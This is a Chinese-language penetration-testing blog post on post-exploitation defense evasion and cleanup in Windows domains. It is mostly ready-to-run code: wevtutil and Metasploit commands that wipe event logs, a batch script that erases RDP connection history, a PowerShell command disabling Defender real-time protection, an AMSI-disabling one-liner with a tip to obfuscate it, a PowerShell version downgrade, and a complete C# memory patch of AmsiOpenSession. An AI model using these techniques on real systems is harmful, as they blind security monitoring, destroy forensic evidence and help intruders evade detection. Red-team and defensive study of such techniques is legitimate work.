---
title: "域渗透 08：防御绕过与痕迹清理"
date: 2025-02-10
tags: [域渗透, 内网]
summary: "介绍渗透后的防御绕过与痕迹清理，包括 Windows 日志清除、日志功能破坏、3389 登录记录清理，以及 AMSI 绕过、PowerShell 降级与内存补丁。"
cover: assets/covers/13.webp
draft: false
---

## 痕迹清理

### Windows日志清除

参考链接：[https://3gstudent.github.io/%E6%B8%97%E9%80%8F%E6%8A%80%E5%B7%A7-Windows%E6%97%A5%E5%BF%97%E7%9A%84%E5%88%A0%E9%99%A4%E4%B8%8E%E7%BB%95%E8%BF%87](https://3gstudent.github.io/%E6%B8%97%E9%80%8F%E6%8A%80%E5%B7%A7-Windows%E6%97%A5%E5%BF%97%E7%9A%84%E5%88%A0%E9%99%A4%E4%B8%8E%E7%BB%95%E8%BF%87)
获取日志分类列表：

```
wevtutil el >1.txt
```

获取单个日志类别的统计信息： eg.

```
wevtutil gli "windows powershell"
```

回显：

```
creationTime: 2016-11-28T06:01:37.986Z
lastAccessTime: 2016-11-28T06:01:37.986Z
lastWriteTime: 2017-08-08T08:01:20.979Z
fileSize: 1118208
attributes: 32
numberOfLogRecords: 1228
oldestRecordNumber: 1
```

查看指定日志的具体内容：

```
wevtutil qe /f:text "windows powershell"
```

删除单个日志类别的所有信息：

```
wevtutil cl "windows powershell"
```

### 破坏Windows日志记录功能

利用工具

- [Invoke-Phant0m](https://github.com/hlldz/Invoke-Phant0m)
- [Windwos-EventLog-Bypass](https://github.com/3gstudent/Windwos-EventLog-Bypass)

### Metasploit

```
run clearlogs
clearev
```

### 3389登陆记录清除

```
@echo off
@reg delete "HKEY_CURRENT_USER\Software\Microsoft\Terminal Server Client\Default" /va /f
@del "%USERPROFILE%\My Documents\Default.rdp" /a
@exit
```

## Bypass AMSI

[How to Bypass AMSI](https://0range-x.github.io/2022/01/23/AMSI/)

管理员权限关闭amsi

```powershell
Set-MpPreference -DisableRealtimeMonitoring $true
```

### 一键关闭AMSI

```powershell
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPubilc,Static').SetValue($null,$true)
```

被加黑了，可以混淆过

### powershell降级

```
powershell.exe -version 2   //改变powershell运行版本
```

### 内存补丁

```
$p=@"
using System;
using System.Linq;
using System.Runtime.InteropServices;
public class Program
{
[DllImport("kernel32")]
public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
[DllImport("kernel32")]
public static extern IntPtr LoadLibrary(string name);
[DllImport("kernel32")]
public static extern IntPtr VirtualProtect(IntPtr lpAddress, UIntPtr dwSize,
uint flNewProtect, out uint lpfloldProtect);
public static void Bypass()
{
String a =
"isma";
IntPtr lib = LoadLibrary(String.Join(""
, a.Reverse().ToArray()) +
"
.dll");
IntPtr addr = GetProcAddress(lib,
"AmsiOpenSession");
uint old = 0;
byte[] p;
p = new byte[6];
p[0] = 0xB8;
p[1] = 0xFF;
p[2] = 0xFF;
p[3] = 0xFF;
p[4] = 0xFF;
p[5] = 0xC3;
VirtualProtect(addr, (UIntPtr)p.Length, 0x04, out old);
Marshal.Copy(p, 0, addr, p.Length);
VirtualProtect(addr, (UIntPtr)p.Length, old, out old);
	}
}
"@
Add-Type $p
[Program]::Bypass()
```

参考链接：

```
https://github.com/NyDubh3/Pentesting-Active-Directory-CN
https://github.com/shmilylty/Intranet_Penetration_Tips
```

Peace.